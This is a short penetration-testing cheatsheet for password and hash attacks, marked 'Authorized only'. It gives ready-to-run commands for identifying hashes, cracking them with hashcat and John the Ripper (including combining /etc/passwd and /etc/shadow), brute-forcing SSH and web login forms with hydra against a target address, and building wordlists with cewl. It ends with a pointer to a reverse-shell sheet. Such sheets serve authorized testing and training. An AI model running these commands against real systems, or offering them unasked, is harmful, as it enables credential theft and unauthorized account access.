# Cheatsheet — Password & Hash Attacks. Authorized only.
```bash
export TARGET=10.10.10.10
```
## Identify a hash
```bash
hashid '$6$abc...'          # or: hash-identifier
```
## Crack with hashcat (GPU)
```bash
hashcat -m 1800 hashes.txt /usr/share/wordlists/rockyou.txt        # sha512crypt
hashcat -m 0    hashes.txt rockyou.txt                             # raw MD5
hashcat -m 1000 hashes.txt rockyou.txt -r rules/best64.rule        # NTLM + rules
```
Common modes: 0 MD5 · 100 SHA1 · 1000 NTLM · 1800 sha512crypt · 3200 bcrypt · 13100 Kerberoast · 18200 AS-REP
## Crack with John
```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
unshadow /etc/passwd /etc/shadow > unshadowed ; john unshadowed
```
## Online / service brute force (throttle, stay in scope)
```bash
hydra -L users.txt -P rockyou.txt $TARGET ssh -t 4
hydra -l admin -P rockyou.txt $TARGET http-post-form "/login:user=^USER^&pass=^PASS^:F=incorrect"
```
## Make a targeted wordlist
```bash
cewl -d 2 -m 5 http://$TARGET -w custom.txt
```
**Next:** `hopeup sheet revshells` / `post-exploitation`
